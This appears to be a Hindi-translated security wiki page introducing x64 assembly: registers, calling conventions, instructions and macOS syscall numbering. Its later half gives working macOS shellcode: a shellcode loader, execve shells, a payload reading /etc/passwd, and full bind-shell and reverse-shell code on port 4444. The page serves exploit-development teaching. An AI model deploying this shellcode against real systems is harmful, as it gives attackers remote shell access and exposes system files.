# <span class="translation-source-anchor" id="introduction-to-x64"></span>x64 का परिचय

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**x64 का परिचय**

x64, जिसे x86-64 या AMD64 के नाम से भी जाना जाता है, x86 निर्देश-समुच्चय आर्किटेक्चर का 64-बिट विस्तार है। यह डेस्कटॉप और सर्वर कंप्यूटिंग में अब भी व्यापक रूप से प्रचलित है और Intel-आधारित Macs में उपयोग होने वाला आर्किटेक्चर है; Apple-silicon Macs इसके बजाय arm64 का उपयोग करते हैं। Intel के आर्किटेक्चर मैन्युअल नीचे संक्षेप में दिए गए रजिस्टरों, निर्देश-समुच्चय और ऑपरेटिंग मोड को परिभाषित करते हैं। <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**रजिस्टर**

x64, x86 आर्किटेक्चर का विस्तार करता है और इसमें **16 सामान्य-उद्देश्य रजिस्टर** शामिल हैं, जिन्हें `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi`, और `r8` से `r15` तक के नाम दिए गए हैं। इनमें से हर एक **64-बिट** (8-बाइट) मान संग्रहीत कर सकता है। संगतता और विशेष कार्यों के लिए इन रजिस्टरों में 32-बिट, 16-बिट और 8-बिट सब-रजिस्टर भी होते हैं।

1. **`rax`** - पारंपरिक रूप से फ़ंक्शन से मिलने वाले **रिटर्न मानों** के लिए उपयोग किया जाता है।
2. **`rbx`** - मेमोरी ऑपरेशन के लिए अक्सर **बेस रजिस्टर** के रूप में उपयोग किया जाता है।
3. **`rcx`** - आम तौर पर **लूप काउंटर** के लिए उपयोग किया जाता है।
4. **`rdx`** - विस्तारित अंकगणितीय ऑपरेशन सहित कई भूमिकाओं में उपयोग किया जाता है।
5. **`rbp`** - स्टैक फ़्रेम के लिए **बेस पॉइंटर**।
6. **`rsp`** - **स्टैक पॉइंटर**, जो स्टैक के शीर्ष का पता रखता है।
7. **`rsi`** और **`rdi`** - स्ट्रिंग/मेमोरी ऑपरेशन में **स्रोत** और **गंतव्य** इंडेक्स के लिए उपयोग किए जाते हैं।
8. **`r8`** से **`r15`** तक - x64 में शामिल किए गए अतिरिक्त सामान्य-उद्देश्य रजिस्टर।

### <span class="translation-source-anchor" id="calling-convention"></span>**कॉलिंग कन्वेंशन**

x64 कॉलिंग कन्वेंशन ऑपरेटिंग सिस्टम के अनुसार अलग-अलग होता है। उदाहरण के लिए:

- **Windows**: पहले **चार पैरामीटर** **`rcx`**, **`rdx`**, **`r8`** और **`r9`** रजिस्टरों में पास किए जाते हैं। इसके बाद के पैरामीटर स्टैक पर पुश किए जाते हैं। रिटर्न मान **`rax`** में होता है।
- **System V (आमतौर पर UNIX-जैसे सिस्टम में उपयोग किया जाता है)**: पहले **छह पूर्णांक या पॉइंटर पैरामीटर** **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, और **`r9`** रजिस्टरों में पास किए जाते हैं। रिटर्न मान भी **`rax`** में होता है।

यदि फ़ंक्शन में छह से अधिक इनपुट हों, तो **बाकी इनपुट स्टैक पर पास किए जाते हैं**। स्टैक पॉइंटर **RSP** का **16 बाइट के अनुसार संरेखित** होना आवश्यक है, यानी कोई भी कॉल होने से पहले उसके द्वारा इंगित किया गया पता 16 से विभाज्य होना चाहिए। इसका मतलब है कि आम तौर पर हमें फ़ंक्शन कॉल करने से पहले यह सुनिश्चित करना होगा कि हमारे शेलकोड में RSP सही ढंग से संरेखित हो। हालाँकि, व्यवहार में, यह आवश्यकता पूरी न होने पर भी सिस्टम कॉल कई बार काम करती हैं।

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swift में कॉलिंग कन्वेंशन

Swift का अपना **कॉलिंग कन्वेंशन** है, जिसे [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64) में देखा जा सकता है

### <span class="translation-source-anchor" id="common-instructions"></span>**सामान्य निर्देश**

x64 निर्देशों का एक समृद्ध समूह है, जो पुराने x86 निर्देशों के साथ संगतता बनाए रखते हुए नए निर्देश भी प्रस्तुत करता है।

- **`mov`**: किसी मान को एक **रजिस्टर** या **मेमोरी स्थान** से दूसरे में **स्थानांतरित** करें।
  - उदाहरण: `mov rax, rbx` — `rbx` का मान `rax` में ले जाता है।
- **`push`** और **`pop`**: मानों को **स्टैक** पर भेजें या वहाँ से निकालें।
  - उदाहरण: `push rax` — `rax` में मौजूद मान को स्टैक पर भेजता है।
  - उदाहरण: `pop rax` — स्टैक से सबसे ऊपर का मान निकालकर `rax` में रखता है।
- **`add`** और **`sub`**: **जोड़** और **घटाव** के ऑपरेशन।
  - उदाहरण: `add rax, rcx` — `rax` और `rcx` के मान जोड़कर परिणाम `rax` में रखता है।
- **`mul`** और **`div`**: **गुणा** और **भाग** के ऑपरेशन। ध्यान दें: ऑपरेंड के उपयोग के संबंध में इनके विशिष्ट व्यवहार होते हैं।
- **`call`** और **`ret`**: इनका उपयोग **फ़ंक्शन कॉल करने** और **फ़ंक्शन से लौटने** के लिए किया जाता है।
- **`int`**: सॉफ़्टवेयर **इंटरप्ट** शुरू करने के लिए उपयोग किया जाता है। उदाहरण के लिए, 32-बिट x86 Linux में सिस्टम कॉल के लिए `int 0x80` का उपयोग किया जाता था।
- **`cmp`**: दो मानों की **तुलना** करता है और परिणाम के आधार पर CPU के फ़्लैग सेट करता है।
  - उदाहरण: `cmp rax, rdx` — `rax` की `rdx` से तुलना करता है।
- **`je`, `jne`, `jl`, `jge`, ...**: **शर्तीय जंप** निर्देश, जो पिछले `cmp` या टेस्ट के परिणामों के आधार पर नियंत्रण प्रवाह बदलते हैं।
  - उदाहरण: `cmp rax, rdx` निर्देश के बाद, `je label` — यदि `rax`, `rdx` के बराबर हो, तो `label` पर जंप करता है।
- **`syscall`**: कुछ x64 सिस्टमों (जैसे आधुनिक Unix) में **सिस्टम कॉल** के लिए उपयोग किया जाता है।
- **`sysenter`**: कुछ प्लेटफ़ॉर्म पर सिस्टम कॉल के लिए एक अनुकूलित **निर्देश**।

### <span class="translation-source-anchor" id="function-prologue"></span>**फ़ंक्शन प्रोलॉग**

1. **पुराने बेस पॉइंटर को पुश करें**: `push rbp` (कॉलर का बेस पॉइंटर सहेजता है)
2. **वर्तमान स्टैक पॉइंटर को बेस पॉइंटर पर ले जाएँ**: `mov rbp, rsp` (वर्तमान फ़ंक्शन के लिए नया बेस पॉइंटर सेट करता है)
3. **लोकल वेरिएबल्स के लिए स्टैक पर जगह आवंटित करें**: `sub rsp, <size>` (जहाँ `<size>` आवश्यक बाइट्स की संख्या है)

### <span class="translation-source-anchor" id="function-epilogue"></span>**फ़ंक्शन एपिलॉग**

1. **वर्तमान बेस पॉइंटर को स्टैक पॉइंटर पर ले जाएँ**: `mov rsp, rbp` (लोकल वेरिएबल्स की जगह खाली करें)
2. **पुराने बेस पॉइंटर को स्टैक से पॉप करें**: `pop rbp` (कॉलर का बेस पॉइंटर पुनर्स्थापित करता है)
3. **वापस लौटें**: `ret` (कॉलर को नियंत्रण लौटाता है)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>सिस्टम कॉल

सिस्टम कॉल की अलग-अलग श्रेणियाँ होती हैं; आप उन्हें [**यहाँ देख सकते हैं**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

इसके बाद, आप हर सिस्टम कॉल का नंबर [**इस URL पर देख सकते हैं**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

इसलिए, **Unix/BSD श्रेणी** से `open` सिस्टम कॉल (**5**) करने के लिए आपको इसमें यह जोड़ना होगा: `0x2000000`

इसलिए, open कॉल करने के लिए सिस्टम कॉल नंबर `0x2000005` होगा

### <span class="translation-source-anchor" id="shellcodes"></span>शेलकोड

कंपाइल करने के लिए:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

बाइट्स निकालने के लिए:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>शेलकोड की जाँच के लिए C कोड</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>शेल

नीचे दिए गए न्यूनतम उदाहरण macOS x86-64 सिस्टम कॉल कन्वेंशन का उपयोग करके `execve` को कॉल करते हैं:

संबंधित ARM64 कार्यान्वयन और उसके मूल शेलकोड स्रोत के लिए, [ARM64 बेसिक असेंबली पेज](arm64-basic-assembly.md#shell) देखें।

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat से पढ़ें

लक्ष्य `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` निष्पादित करना है, इसलिए दूसरा आर्ग्युमेंट (x1) पैरामीटरों का एक ऐरे है (जो मेमोरी में पतों के स्टैक के रूप में होता है)।

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>sh के साथ कमांड चलाएँ

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>बाइंड शेल

[https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) से बाइंड शेल **पोर्ट 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल

[https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html) से रिवर्स शेल। **127.0.0.1:4444**<sup>[[3]](#references)</sup> पर रिवर्स शेल

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Intel - Intel 64 और IA-32 आर्किटेक्चर सॉफ़्टवेयर डेवलपर मैनुअल](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444 बाइंड शेल (नल-फ़्री) शेलकोड](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444 रिवर्स शेल शेलकोड](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
